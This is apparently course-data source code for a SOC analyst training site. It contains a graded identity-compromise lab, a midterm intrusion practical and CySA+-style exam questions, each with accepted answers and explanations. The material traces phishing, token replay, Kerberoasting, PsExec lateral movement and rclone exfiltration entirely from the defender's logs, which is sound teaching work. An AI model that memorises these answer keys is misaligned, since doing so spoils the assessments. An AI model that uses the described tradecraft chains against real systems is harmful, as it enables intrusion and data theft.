<p>Work in Kestrel Identity Admin, which shows the tenant as it stands at 11:40 CST (17:40 UTC), and use Kestrel Search on the same day's SigninLogs, OfficeActivity and AuditLogs exports when you need to count or compare across users. Kestrel Search runs SPL rather than the lesson's KQL, but the field names are the Sentinel ones: <code>UserPrincipalName</code>, <code>IPAddress</code>, <code>ResultType</code>, <code>Operation</code>, <code>Parameters</code>. The sign-in export was flattened: <code>City</code> and <code>Country</code> come from <code>LocationDetails</code>, the device columns from <code>DeviceDetail</code>, and <code>AuthMethods</code> and <code>AuthStepDetail</code> summarize <code>AuthenticationDetails</code>.</p>
<p>The attacker is still active and reacts to what you do. Investigate first. Tasks 9 to 11 have you try containment in different orders; <strong>Restart scenario</strong> under Actions taken resets the tenant between tries.</p>`,
        tools: [
          { id: 'identity', scenario: 'w08-aitm', user: 'mreyes', label: 'Open Maria Reyes in Kestrel Identity Admin' }
        ],
        search: { datasets: ['w08-kestrel-signinlogs-2027-03-02', 'w08-kestrel-officeactivity-2027-03-02', 'w08-kestrel-auditlogs-2027-03-02'], query: 'index=cloud sourcetype=azure:aad:signin UserPrincipalName="mreyes@kestrelmfg.example" | sort 0 _time | table _time, IPAddress, City, Country, ResultType, AuthStepDetail, DeviceName, UserAgent', earliest: '03/02/2027:00:00:00', latest: '03/02/2027:17:40:01' },
        steps: [
          { text: 'In Identity Admin, open Maria Reyes and her sign-ins. For each IP, read the location, device and Authentication details tab. Find the proxy sign-in and the token replay (tasks 1 to 3).', min: 10 },
          { text: 'Read her inbox rules and the mailbox audit for the replay IP, then the directory audit log and Enterprise applications (tasks 4 to 6).', min: 8 },
          { text: 'In Kestrel Search, find every user with declined MFA pushes today and count them (tasks 7 and 8).', min: 6 },
          { text: 'Containment test 1: remove the inbox rule before doing anything else, advance the clock 30 minutes and read the mailbox audit (task 9). Then restart the scenario.', min: 5 },
          { text: 'Containment test 2: revoke Maria\'s sessions and nothing else, advance past 18:50 UTC and read the attacker\'s sign-ins (task 10). Restart again.', min: 5 },
          { text: 'Contain in order: revoke sessions, reset the password, then remove every persistence item you found in tasks 4 to 6. Advance an hour and confirm every attempt from the attacker fails (task 11). Note your order for the Submit step.', min: 9 }
        ],
        files: [
          { name: 'kestrel-signinlogs-2027-03-02.csv', path: 'data/labs/w08/kestrel-signinlogs-2027-03-02.csv', note: 'SigninLogs export, 240 rows, UTC.' },
          { name: 'kestrel-officeactivity-2027-03-02.csv', path: 'data/labs/w08/kestrel-officeactivity-2027-03-02.csv', note: 'OfficeActivity (Unified Audit Log) export, 123 rows, UTC.' },
          { name: 'kestrel-auditlogs-2027-03-02.csv', path: 'data/labs/w08/kestrel-auditlogs-2027-03-02.csv', note: 'Entra ID AuditLogs export, 10 rows, UTC.' }
        ],
        data: `<p>Email gateway record for the lure (UTC):</p>
<pre class="data">2027-03-02T15:12:48Z  delivered  from="SharePoint Online" &lt;no-reply@kestrelmfg-docs.test&gt;
  to=mreyes@kestrelmfg.example  subject="Shared document: Q2 pricing review"
  url=hxxps://login.kestrelmfg-docs[.]test/common/oauth2/v2.0/authorize?client_id=...
  SPF=pass (kestrelmfg-docs.test)  DKIM=pass (kestrelmfg-docs.test)  DMARC=pass
  clicked=2027-03-02T15:13:40Z  click_ip=203.0.113.5</pre>
<table>
<tr><th>Known good for mreyes</th><th>Value</th></tr>
<tr><td>Laptop</td><td>KST-LT-0442, compliant, Edge on Windows</td></tr>
<tr><td>Normal sign-in IP</td><td>203.0.113.5 (Kestrel egress, Kansas City)</td></tr>
</table>`,
        tasks: [
          { q: 'From which IP did the adversary-in-the-middle proxy complete Maria\'s sign-in with MFA?', accept: ['203.0.113.54'], hint: 'Look for her sign-in with MFA successfully completed, no device name, and a country other than US.', explain: '203.0.113.54 (Frankfurt, DE) shows 50074 then success with "Password; Mobile app notification" and "MFA successfully completed" less than a minute after she clicked the link. The user agent is her own Edge browser, passed through by the proxy, but there is no device ID: it was not her laptop talking to Microsoft.' },
          { q: 'At what UTC time (HH:MM:SS) did the AiTM sign-in succeed?', accept: ['15:14:31', '15:14:31z', '2027-03-02t15:14:31z', '2027-03-02t15:14:31.000z', '2027-03-02 15:14:31'], hint: 'ResultType 0 from the proxy IP.', explain: '15:14:31 UTC (09:14:31 CST). The 50074 at 15:14:02 is the same flow pausing for MFA; both rows share one CorrelationId.' },
          { q: 'Which IP replayed the stolen session and then created the inbox rule?', accept: ['192.0.2.140'], hint: 'Find "MFA requirement satisfied by claim in the token" from an IP that is not 203.0.113.5. OfficeActivity adds a port to the IP.', explain: '192.0.2.140 (Ashburn, US) signs in at 15:19:47 with no password and no MFA prompt, only a claim in the token, from Chrome on Linux. The same IP (with ports such as :56088) creates and edits the inbox rule, reads mail, consents to the app and sends the six fraudulent messages.' },
          { q: 'Which folder does the malicious inbox rule move messages to?', accept: ['RSS Feeds', 'rss feeds folder', 'RSS'], hint: 'Read the MoveToFolder parameter of the New-InboxRule row.', explain: 'MoveToFolder is RSS Feeds, a folder almost nobody opens. Combined with MarkAsRead True, StopProcessingRules True, the rule name ";;" and the keywords invoice, payment, wire, bank and remittance (plus ACH and routing added by Set-InboxRule at 16:05:37), it hides every vendor reply about the payment change.' },
          { q: 'What is the display name of the OAuth application Maria\'s account consented to?', accept: ['Mail Archive Sync'], hint: 'AuditLogs, OperationName "Consent to application", initiated from the replay IP.', explain: 'Mail Archive Sync, unverified publisher, user (not admin) consent at 15:33:12 for Mail.ReadWrite, Mail.Send, offline_access and User.Read. offline_access gives it a refresh token, so it keeps mail access after a password reset until the grant is removed.' },
          { q: 'What persistence did the attacker add at 15:46:30 UTC? Give the AuditLogs OperationName.', accept: ['User registered security info'], hint: 'Same IP, different category of change.', explain: '"User registered security info": an Authenticator app registered from 192.0.2.140. With their own MFA method, the attacker could sign in fresh after the session is revoked. It must be removed during containment (T1098.005).' },
          { q: 'Which other user was targeted by MFA fatigue today? Give the account name.', accept: ['dlang', 'dlang@kestrelmfg.example', 'kestrel\\dlang'], hint: 'Look for ResultType 500121 with "user declined".', explain: 'dlang (Dale Lang, Finance) shows 50074 from 192.0.2.77 at 03:10:22 UTC (21:10 CST on March 1), which means the attacker had his correct password, followed by repeated declined pushes. No sign-in succeeded, but his password must be reset.' },
          { q: 'How many MFA push requests did that user decline?', accept: ['11', 'eleven'], hint: 'Count his ResultType 500121 rows.', explain: 'Eleven 500121 rows between 03:10:51 and about 03:24 UTC, all "MFA denied; user declined the authentication" from 192.0.2.77. The lesson\'s KQL threshold of 5 per hour would have caught it.' },
          { q: 'Remove the malicious inbox rule before revoking anything, then advance the clock 30 minutes. Which operation from the replay IP (task 3) in the mailbox audit shows what happened to the rule?', accept: ['New-InboxRule', 'newinboxrule', 'new inboxrule'], hint: 'Maria\'s mailbox audit, newest first. Look past the MailItemsAccessed rows for a rule operation after your own Remove-InboxRule.', explain: 'New-InboxRule: the attacker still had a working session, so at the next token replay they created the rule again. Cleaning up while the attacker can still sign in only shows them what you found. Cut off access first, then remove what they left behind.' },
          { q: 'Restart the scenario, revoke Maria\'s sessions and do nothing else, then advance past 18:50 UTC. What ResultType does the attacker\'s fresh sign-in with her password return?', accept: ['0', 'success', '0 success', 'zero'], hint: 'Sign-ins from the replay IP after 18:47 UTC. Open the Authentication details: which method satisfied MFA?', explain: '0, success. Revoking sessions stopped the token replays with 50173, but at 18:47 the attacker signed in again with Maria\'s password and passed MFA with the Authenticator app they registered at 15:46. They now hold a fresh session. A revoke without a password reset and without deleting the attacker\'s method only interrupts them.' },
          { q: 'Restart and contain in this order: revoke sessions, reset the password, then remove the persistence from tasks 6, 4 and 5 in that order. Advance one hour. What ResultType does the task 5 application get from then on?', accept: ['65001'], hint: 'Maria\'s sign-ins, non-interactive, filtered on the application from task 5.', explain: '65001: there is no consent grant for this user and application. Revoking sessions alone gives the app 50173 for its old refresh token, but the grant stays: the moment the attacker gets any session for Maria again, the app is handed new tokens without asking. Removing the consent closes that door. With all five steps done, every attempt from 192.0.2.140 fails (50173 for tokens, 50126 for the old password) and the rule stays deleted.' }
        ]
      },
      check: { questions: [
        { q: 'A user approved an MFA push and minutes later a sign-in from a different IP shows "MFA requirement satisfied by claim in the token" with no device ID. What BEST explains this?', options: ['MFA fatigue, where the user finally approved one of many repeated pushes from the attacker', 'Password spraying that found the same password on a second account', 'A stolen session cookie being replayed after adversary-in-the-middle phishing', 'Legacy authentication (IMAP or POP) bypassing the MFA requirement'], answer: 2, explain: 'The second sign-in did not prompt for a password or MFA; it presented a token. Paired with an earlier MFA-complete sign-in from an unusual IP, this is the AiTM pattern: the proxy captured the session and the attacker replayed it.' },
        { q: 'Which control would have stopped the AiTM attack even after Maria entered her password and approved the push?', options: ['SMS one-time codes instead of push', 'Phishing-resistant MFA (FIDO2 or passkeys)', 'Disabling the RSS Feeds folder', 'A 16-character minimum password length for all users'], answer: 1, explain: 'FIDO2 keys and passkeys are bound to the real site\'s origin, so a proxy on another domain cannot complete them. SMS and push are both phishable through a proxy. Requiring a compliant device in Conditional Access would also have blocked the replay.' },
        { q: 'Sign-in logs show one 50074 for a user from an unknown IP, followed by fourteen 500121 failures with "user declined" over 20 minutes. Nothing succeeded. What should the analyst conclude?', options: ['Conditional Access blocked the attempts, so the 500121 codes are policy failures that need no action', 'The account is safe because MFA held and no sign-in succeeded; close the alert', 'The attacker has the user\'s correct password and is attempting MFA fatigue; reset the password', 'The user has a broken phone'], answer: 2, explain: '50074 means the password was correct and MFA was demanded. The declined pushes are MFA fatigue (T1621). The password is compromised even though MFA held.' },
        { q: 'An analyst resets the password of a user whose session was stolen through AiTM. Two hours later, OfficeActivity shows the attacker still reading mail. What step was MOST likely missed?', options: ['Revoking the user\'s sessions and refresh tokens', 'Enabling mailbox auditing', 'Running a full antivirus scan on the user\'s laptop', 'Changing the user\'s display name'], answer: 0, explain: 'Existing sessions and refresh tokens can survive a password reset. Revoke sessions (and remove attacker MFA methods and OAuth grants) so the stolen tokens stop working.' },
        { q: 'Which OfficeActivity operation records an inbox rule created in Outlook on the web or with PowerShell?', options: ['Add-MailboxPermission', 'UserLoggedIn', 'MailItemsAccessed', 'New-InboxRule'], answer: 3, explain: 'New-InboxRule (and Set-InboxRule for edits) appear with RecordType ExchangeAdmin. Rules made from the Outlook desktop client appear as UpdateInboxRules, so hunts should include all three.' },
        { q: 'Which KQL query correctly counts declined MFA requests per user per hour?', options: ['SigninLogs | summarize Denied = count() by ResultType == 500121, UserPrincipalName', 'SigninLogs | where ResultType == 500121 | summarize Denied = count() by UserPrincipalName, bin(TimeGenerated, 1h)', 'SigninLogs | project ResultType == 500121 | summarize count() by bin(1h), UserPrincipalName', 'SigninLogs | join 500121 on UserPrincipalName'], answer: 1, explain: 'Filter with where, then summarize count() grouped by user and a one-hour time bin. The other options skip the where filter or the time bin, or misuse project and join.' },
        { q: 'An AuditLogs entry shows "Consent to application" by a standard user for an unverified app requesting Mail.ReadWrite, Mail.Send and offline_access. Why is this serious even if the user\'s password is reset?', options: ['The app keeps its own grant and refresh token until the consent is removed', 'Consent grants disable MFA', 'The app is granted Global Administrator rights over the whole tenant', 'The app receives the new password through the password reset notification email'], answer: 0, explain: 'An OAuth grant is independent of the password. The app keeps access through its refresh token until the grant is revoked and the service principal is removed or disabled (T1528).' },
        { q: 'Which inbox rule is MOST suspicious?', options: ['Name "Out of office", AutoReply enabled', 'Name "Newsletters", From news@vendor.example, MoveToFolder Newsletters, MarkAsRead True, StopProcessingRules True', 'Name ",,", SubjectOrBodyContainsWords "invoice;payment", MoveToFolder Conversation History, MarkAsRead True', 'Name "Plant 1 shift reports", From shiftlead@kestrelmfg.example, MoveToFolder Shift Reports'], answer: 2, explain: 'A punctuation-only name, finance keywords, a folder nobody checks and MarkAsRead are the classic BEC hiding rule (T1564.008).' },
        { q: 'In SigninLogs, ConditionalAccessStatus is notApplied on a successful sign-in from an unmanaged device. What does that tell the analyst?', options: ['A Conditional Access policy evaluated the sign-in and blocked it', 'No Conditional Access policy applied to this sign-in, which may be a coverage gap', 'MFA was completed, so no policy needed to apply', 'A Conditional Access policy applied and required MFA, and the user completed the prompt'], answer: 1, explain: 'notApplied means no policy matched (or the sign-in failed before evaluation). A successful sign-in with no policy coverage deserves a look at the policy scope.' },
        { q: 'OfficeActivity shows ClientIP values like 192.0.2.140:56088. An analyst\'s join to SigninLogs on IP returns no rows. What is the FIRST thing to fix?', options: ['Join on CorrelationId instead', 'Convert TimeGenerated to local time in both tables first', 'Switch to kind=leftanti', 'Strip the port from ClientIP before joining'], answer: 3, explain: 'The SigninLogs IPAddress column has no port, so values never match. Extract the IP (for IPv4, split on ":" and take the first element) before the join.' }
      ] },
      submit: {
        prompt: 'Write the investigation notes for Maria Reyes\'s mailbox takeover: a timeline in UTC and CST from the click to the last fraudulent send, each attacker IP and its role, every persistence mechanism you found, and a containment list in order. Add two sentences on the other user targeted by MFA fatigue (task 7): what the evidence proves and what you would do.',
        minWords: 200,
        rubric: ['Timeline is complete and correct from click to sends, in both time zones', 'Distinguishes the proxy IP from the replay IP and explains the evidence for each', 'Lists all three persistence mechanisms (inbox rule, MFA method, OAuth consent)', 'Containment starts with session revocation and covers rules, MFA method, consent and the sent messages', 'Correctly states that Dale Lang\'s password is compromised']
      }
    },
    {
      n: 3,
      title: 'Midterm',
      summary: '55-question written exam plus a 10-task practical investigation.',
      long: true,
      learn: { html: `
<p>Today is the midterm. It covers weeks 1 to 7: SOC foundations and frameworks, Windows, Sysmon and Active Directory logging, Splunk SPL, Elastic, Sigma and tuning, network traffic analysis, email, phishing and malware triage, and endpoint and Linux investigation. Cloud and identity (this week's Monday and Tuesday) are not on it.</p>
<h4>How the midterm works</h4>
<table>
<tr><th>Part</th><th>What</th><th>Planned time</th></tr>
<tr><td>Practical investigation (the Lab step)</td><td>One intrusion at Kestrel across four log files. 10 graded answers.</td><td>70 minutes</td></tr>
<tr><td>Written exam (the Check step)</td><td>55 original CySA+-style questions, most of them built on a log line or a short scenario.</td><td>about 83 minutes</td></tr>
<tr><td>Executive summary (the Submit step)</td><td>One paragraph on the practical for a non-technical reader.</td><td>10 minutes</td></tr>
</table>
<p>Do the practical first while you are fresh. It is closer to the job, and the written exam will feel easier afterwards. The practical is open book: use your notes, the lessons, Kestrel Search, CyberChef and the other in-site tools. The practical is graded: a lab answer you reveal with "Show the answer" is scored as wrong, so work each one out from the logs. The written exam is closed book. Take it in one sitting and do not look answers up. The site keeps your first attempt (shown as "First attempt X%"), and that is the score your instructor uses, even if you retake the Check later for practice.</p>
<h4>A method for the practical</h4>
<ol>
<li><strong>Read the brief and find patient zero.</strong> Which user, which host, which IP, what time? Write the time zone next to every time.</li>
<li><strong>Follow the process tree.</strong> In Sysmon, start at the first unusual process and walk child to child: event 1 for processes, 3 for connections, 11 for files, 22 for DNS.</li>
<li><strong>Confirm with the network.</strong> Zeek <code>dns.log</code> ties a name to an IP, <code>conn.log</code> shows how often and how much. A beacon is regular timing and small, similar sizes.</li>
<li><strong>Look for persistence, credential access, lateral movement, collection and exfiltration,</strong> in that order. Each one leaves a typical event: a scheduled task, unusual 4769 encryption types, a type 3 logon plus a new service, an archive file, a large outbound transfer.</li>
<li><strong>Pivot on what you learn.</strong> An account found in one log becomes the filter in the next.</li>
</ol>
<h4>A method for the written exam</h4>
<ul>
<li>Read the last sentence first. "FIRST", "BEST" and "MOST likely" change the answer. FIRST usually means the safest step that preserves evidence or stops harm.</li>
<li>When a question shows a log line, find the one field that decides it: an event ID, a logon type, an encryption type, a parent process, a result code.</li>
<li>Eliminate the two options that are clearly wrong, then choose between the remaining two on evidence, not on which sounds more advanced.</li>
<li>Budget about 90 seconds a question. Flag long ones and come back.</li>
</ul>
<div class="callout"><strong>Exam tip:</strong> CySA+ rewards the analyst who verifies before acting and escalates by the book. When two answers are both reasonable, the one that confirms the finding with a second source, or that follows the documented process, is usually right.</div>
` },
      lab: {
        title: 'Midterm practical: the engineering drawings',
        graded: true,
        intro: `<p>Wednesday 2027-03-03. At 11:20 CST the perimeter firewall flagged about 440 MB leaving file server KST-FS-01 (10.20.2.20) to an IP Kestrel has never talked to. Engineering says nobody is uploading anything. Earlier that day, engineer Eva Fischer (<code>efischer</code>, workstation KST-ENG-WS-030, 10.10.30.40) opened a quote attachment from a new supplier. You have four exports, all in UTC: Sysmon from KST-ENG-WS-030 and KST-FS-01, Windows Security and System events from KST-DC-01 and the servers, and Zeek <code>conn.log</code> and <code>dns.log</code> from KST-NSM-01, which sees the internet edge and a span of the server VLAN (so it also sees client DNS queries to the domain controllers). Work the intrusion from the first click to the data leaving.</p>
<p>All four exports are loaded in Kestrel Search by the button below, with the time range set to March 3. Sysmon and Security events are in <code>index=wineventlog</code> (the Security export uses the field <code>EventID</code>), Zeek in <code>index=network</code> with <code>sourcetype=zeek:conn</code> and <code>zeek:dns</code>. Other weeks' data shares those indexes and dates, so keep <code>source="kestrel-midterm-..."</code> in every search. Paste the encoded PowerShell into CyberChef (From Base64, then Decode text UTF-16LE) to read it. Answer each question with a search you could paste into a ticket.</p>`,
        tools: [
          { id: 'decoder', scenario: 'scratch', label: 'Open CyberChef' }
        ],
        search: { datasets: ['w08-kestrel-midterm-sysmon-2027-03-03', 'w08-kestrel-midterm-winsec-2027-03-03', 'w08-kestrel-midterm-zeek-conn-2027-03-03', 'w08-kestrel-midterm-zeek-dns-2027-03-03'], query: 'index=wineventlog source="kestrel-midterm-sysmon-2027-03-03.csv" EventID=1 | sort 0 _time | table _time, host, User, ParentImage, Image, CommandLine', earliest: '03/03/2027:00:00:00', latest: '03/04/2027:00:00:00' },
        steps: [
          { text: 'Read the email gateway record and brief, then confirm patient zero in Search: user, host, IP and time of the attachment open.', min: 5 },
          { text: 'Build the process tree on KST-ENG-WS-030 from Excel to the dropped program with Sysmon events 1, 3, 11 and 22 (start from the preloaded search). Decode the -enc string in CyberChef.', min: 12 },
          { text: 'In the Zeek logs, confirm the C2 domain and IP, and measure the beacon interval over at least five consecutive connections (streamstats or delta on _time).', min: 12 },
          { text: 'Find the persistence mechanism the dropped program created.', min: 6 },
          { text: 'In the Security events, find the credential access on KST-DC-01 (4769 by TicketEncryptionType) and the account the attacker used next (4624, logon type 3).', min: 10 },
          { text: 'Trace the lateral movement to the file server and what the attacker did there, up to the outbound transfer, across Security, Sysmon and Zeek.', min: 15 },
          { text: 'Answer the 10 graded questions, each backed by the search that proves it. A revealed answer is scored as wrong.', min: 10 }
        ],
        files: [
          { name: 'kestrel-midterm-sysmon-2027-03-03.csv', path: 'data/labs/w08/kestrel-midterm-sysmon-2027-03-03.csv', note: 'Sysmon events 1, 3, 11 and 22 from KST-ENG-WS-030 and KST-FS-01, UTC.' },
          { name: 'kestrel-midterm-winsec-2027-03-03.csv', path: 'data/labs/w08/kestrel-midterm-winsec-2027-03-03.csv', note: 'Security events 4624, 4625 and 4769, and System event 7045, UTC.' },
          { name: 'kestrel-midterm-zeek-conn-2027-03-03.log', path: 'data/labs/w08/kestrel-midterm-zeek-conn-2027-03-03.log', note: 'Zeek conn.log (tab-separated, ts in epoch seconds UTC).' },
          { name: 'kestrel-midterm-zeek-dns-2027-03-03.log', path: 'data/labs/w08/kestrel-midterm-zeek-dns-2027-03-03.log', note: 'Zeek dns.log (tab-separated).' }
        ],
        data: `<p>Email gateway, 2027-03-03 (UTC):</p>
<pre class="data">14:41:10  delivered  from=quotes@pumpworks-supply.example  to=efischer@kestrelmfg.example
          subject="RE: Q1 pump housing quote"  attachment=Q1_pump_quote.xlsm (macro-enabled)
          SPF=pass  DKIM=none  DMARC=none (no policy published)  sender first seen: today
14:42:02  delivered  from=noreply@pumpcad.example  to=efischer@kestrelmfg.example  subject="Your license renews in 30 days"
14:47:55  delivered  from=anovak@kestrelmfg.example  to=efischer@kestrelmfg.example  subject="Housing drawings rev C"</pre>`,
        tasks: [
          { q: 'Which process launched the encoded PowerShell command on KST-ENG-WS-030? Give the image name.', accept: ['EXCEL.EXE', 'excel', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE'], hint: 'Sysmon event 1 with -enc in the CommandLine; read ParentImage.', explain: 'EXCEL.EXE, opened from Outlook at 14:52:33 with Q1_pump_quote.xlsm, spawned powershell.exe -nop -w hidden -enc at 14:52:41. An Office application launching hidden, encoded PowerShell is the macro execution (T1204.002 then T1059.001). Decoded in CyberChef (From Base64, Decode text UTF-16LE), it is a download cradle for https://telemetry.cdn-update.test/s.' },
          { q: 'What domain did the malware use for command and control?', accept: ['telemetry.cdn-update.test'], hint: 'Sysmon event 22 from powershell.exe, or decode the -enc string.', explain: 'telemetry.cdn-update.test resolved to 198.51.100.153 (Sysmon 22 at 14:52:42 and Zeek dns.log). The same IP receives the beacon.' },
          { q: 'About how many seconds apart are the beacon connections from 10.10.30.40 to the C2 IP?', accept: ['60', '60 seconds', '60s', 'sixty', '1 minute', 'one minute'], hint: 'Find the IP the task 2 domain resolved to (dns.log), then subtract consecutive ts values in conn.log from 10.10.30.40 to that IP.', explain: 'The gaps fall between about 58.5 and 61.5 seconds, a 60-second interval with small jitter, and every connection is small (about 410 to 470 bytes out). Regular timing and uniform size from one host to one rare external IP is the beacon signature from week 5. There are 217 beacons after the first download.' },
          { q: 'What is the name of the scheduled task created for persistence?', accept: ['OneDriveSyncHelper', '\\OneDriveSyncHelper'], hint: 'Sysmon event 1 for schtasks.exe.', explain: 'schtasks.exe /create /tn "OneDriveSyncHelper" runs sync-helper.exe from the user\'s AppData at every logon (T1053.005). The name imitates OneDrive, but the real OneDrive client lives in Program Files, not in AppData\\Roaming\\Microsoft\\OneDrive.' },
          { q: 'How many service tickets with RC4 encryption (0x17) did 10.10.30.40 request from the domain controller?', accept: ['3', 'three'], hint: 'Filter 4769 on TicketEncryptionType 0x17. Event 4769 writes IPv4 client addresses as ::ffff:10.10.30.40, so match IpAddress="*10.10.30.40".', explain: 'Three 4769 events at 15:20:11 to 15:20:13 for svc_sql, svc_backup and svc_scan, all RC4, all from 10.10.30.40. Every other ticket in the file uses AES (0x12). Requesting RC4 tickets for several service accounts within seconds is Kerberoasting (T1558.003).' },
          { q: 'Which account did the attacker use to move laterally?', accept: ['svc_sql', 'kestrel\\svc_sql', 'svc_sql@corp.kestrelmfg.example'], hint: 'Look for a 4624 logon type 3 from the patient-zero IP to a server, then compare the account with the ones in task 5.', explain: 'svc_sql logged on to KST-FS-01 at 16:42:05 from 10.10.30.40, an engineering workstation. Its normal logons come only from the ERP server 10.20.7.10. Of the three roasted accounts, svc_sql\'s password was the one cracked.' },
          { q: 'Which host did the attacker move to?', accept: ['KST-FS-01', 'kst-fs-01.corp.kestrelmfg.example', '10.20.2.20'], hint: 'Read which computer recorded the logon you found in task 6.', explain: 'KST-FS-01, the file server holding D:\\Shares\\Engineering\\Drawings.' },
          { q: 'What service name was installed on that host for remote execution (System event 7045)?', accept: ['PSEXESVC', 'psexesvc.exe'], hint: 'System channel, event 7045.', explain: 'PSEXESVC at 16:42:07, two seconds after the svc_sql logon. The attacker ran PsExec renamed to ps.exe on the workstation, but the service it installs on the target is still PSEXESVC (T1569.002 Service Execution, T1021.002 SMB/Windows Admin Shares).' },
          { q: 'What is the file name of the archive the attacker staged on the file server?', accept: ['eng_drawings.7z', 'C:\\ProgramData\\pm\\eng_drawings.7z'], hint: 'Sysmon event 11 (file created) on KST-FS-01 after the remote service started; look for an archive file extension.', explain: '7za.exe compressed D:\\Shares\\Engineering\\Drawings\\* into C:\\ProgramData\\pm\\eng_drawings.7z with a password, finished at 16:58:44 (T1560.001 Archive via Utility).' },
          { q: 'To which domain was the archive uploaded?', accept: ['files.drop-share.test'], hint: 'DNS queries (Sysmon 22 or Zeek dns.log) from the file server after the archive was written.', explain: 'rclone.exe resolved files.drop-share.test (203.0.113.57) at 17:08:31, and Zeek shows nine HTTPS connections from 10.20.2.20 carrying about 442.6 MB outbound, matching the firewall alert. rclone to a file-sharing host is Exfiltration to Cloud Storage (T1567.002).' }
        ]
      },
      check: {
        title: 'Midterm written exam (weeks 1-7)',
        questions: [
          { q: 'EDR alert: on KST-FIN-WS-014, WINWORD.EXE spawned powershell.exe -nop -w hidden -enc (base64). The user says she only opened an invoice. Under Kestrel\'s standard, what is the BEST disposition and action?', options: ['False positive; close as normal Office behavior', 'True positive; P4, no escalation needed', 'Benign true positive; macros often call PowerShell, so document and close', 'True positive; escalate to Tier 2 as P2 and request host isolation'], answer: 3, explain: 'Office spawning hidden, encoded PowerShell after a user opened a document is confirmed malicious execution on a finance host. That is a P2 true positive and any confirmed host compromise is escalated.' },
          { q: 'An intrusion began at 02:00, the SOC detected it at 06:30, and the host was contained at 09:00. What were the time to detect and the time to respond for this incident?', options: ['4.5 hours and 2.5 hours', '7 hours and 2.5 hours', '4.5 hours and 7 hours', '2.5 hours and 4.5 hours'], answer: 0, explain: 'Time to detect runs from start (02:00) to detection (06:30): 4.5 hours. Time to respond runs from detection to containment (09:00): 2.5 hours. Averaged across incidents, these become MTTD and MTTR.' },
          { q: 'The email gateway quarantined a weaponized attachment before it reached any mailbox. At which Cyber Kill Chain stage was the attack stopped?', options: ['Actions on Objectives', 'Reconnaissance', 'Delivery', 'Installation'], answer: 2, explain: 'Delivery is the transmission of the weapon to the target. Blocking it at the gateway breaks the chain before exploitation.' },
          { q: 'An analyst finds that a C2 domain\'s registrant email also registered six other domains, and searches for Kestrel hosts that contacted any of them. Which Diamond Model vertex is the analyst expanding?', options: ['Capability (the malware and tools)', 'Infrastructure', 'Adversary', 'Victim'], answer: 1, explain: 'Domains and IPs are infrastructure. Pivoting from one domain to others with the same registrant expands the infrastructure vertex, which then reveals more victims.' },
          { q: 'T1003.006 (DCSync) belongs to which ATT&CK tactic?', options: ['Lateral Movement', 'Privilege Escalation', 'Credential Access', 'Collection'], answer: 2, explain: 'DCSync is a sub-technique of OS Credential Dumping (T1003), under the Credential Access tactic.' },
          { q: 'A Suricata alert fires for "ET SCAN Nmap" against internal servers. The source is KST-VSCAN-01 (10.20.5.40) during its approved weekly scan window. What is the disposition?', options: ['Benign true positive', 'False negative', 'True positive, escalate', 'False positive'], answer: 0, explain: 'The scan really happened, so the alert was correct, but it was authorized. That is a benign true positive. The fix is a scoped tuning exception, not disabling the rule.' },
          { q: 'KST-DC-01 logs 4625 events from 10.10.20.88 for 312 different accounts in 6 minutes, one or two failures per account, Status 0xC000006A. What is happening?', options: ['Kerberoasting', 'Account lockout policy misconfiguration', 'Brute force against one account', 'Password spraying (T1110.003)'], answer: 3, explain: 'Few attempts against many accounts from one source, with 0xC000006A (bad password for a valid account), is password spraying, designed to stay under the lockout threshold.' },
          { q: 'Within 4 seconds, one workstation requested 4769 service tickets for svc_sql, svc_backup and svc_scan, each with TicketEncryptionType 0x17. Every other ticket in the domain uses 0x12. What is this?', options: ['Golden ticket use', 'Kerberoasting', 'AS-REP roasting', 'Normal service access'], answer: 1, explain: '0x17 is RC4-HMAC, which is far faster to crack offline than AES. Requesting RC4 service tickets for several service accounts in seconds is Kerberoasting (T1558.003).' },
          { q: 'Event 4662 on a domain controller shows a standard user account accessing an object with the property GUID 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2 (DS-Replication-Get-Changes-All). The account is not a domain controller. What should the analyst suspect?', options: ['DCSync', 'Kerberos pre-authentication failure', 'A new computer joining the domain', 'Group Policy update'], answer: 0, explain: 'Directory replication rights used by an account that is not a domain controller is the DCSync pattern: the attacker asks a DC to replicate password hashes, including krbtgt.' },
          { q: 'Which Windows event shows that the Security log was cleared?', options: ['4720', '4688', '1102', '7045'], answer: 2, explain: 'Security event 1102 records that the audit log was cleared, a classic defense impairment step (T1685.005 Clear Windows Event Logs). 4720 is account creation, 4688 process creation, 7045 service installation.' },
          { q: 'A 4624 event on KST-SQL-01 shows Logon Type 10 from 10.10.40.22. How did the user log on?', options: ['Interactively at the console', 'Through Remote Desktop', 'As a service', 'Over the network to a file share'], answer: 1, explain: 'Logon type 10 is RemoteInteractive, which is Remote Desktop. Type 3 is network, type 2 interactive at the console, type 5 service.' },
          { q: 'Which Sysmon event ID BEST detects a process opening a handle to lsass.exe to dump credentials?', options: ['Event 22', 'Event 1', 'Event 3', 'Event 10'], answer: 3, explain: 'Sysmon event 10 (ProcessAccess) records one process opening another, including the requested access mask. TargetImage lsass.exe from an unusual source process is the credential dumping signal.' },
          { q: 'On a workstation, 4720 is followed 10 seconds later by 4732 adding the new account to the local Administrators group. What does this pair show?', options: ['A domain group membership change replicated to the workstation', 'A normal user logon', 'A password reset followed by an account unlock', 'A new local account given admin rights, likely persistence'], answer: 3, explain: '4720 is a user account created; 4732 is a member added to a security-enabled local group. A new local admin account is persistence (T1136.001) unless a change ticket covers it.' },
          { q: 'Sysmon event 1 on KST-ERP-01, which serves the ERP web front end with IIS, shows ParentImage w3wp.exe and Image cmd.exe with CommandLine "cmd /c whoami". What is the MOST likely cause?', options: ['A web shell executing commands through the web server', 'A Windows Update task', 'An administrator testing the site through Remote Desktop', 'A scheduled IIS restart'], answer: 0, explain: 'The IIS worker process should not launch shells. w3wp.exe spawning cmd.exe running whoami is the classic web shell pattern (T1505.003).' },
          { q: 'What do Chainsaw and Hayabusa do?', options: ['Push and audit Windows Firewall policy across all endpoints from one central console', 'Capture and index network packets for later replay', 'Rapidly search and hunt across raw EVTX files, including with Sigma rules', 'Decrypt Kerberos tickets'], answer: 2, explain: 'Both are fast triage tools that parse Windows event logs directly and apply Sigma-based detection rules, so an analyst can hunt in EVTX from a host without a SIEM.' },
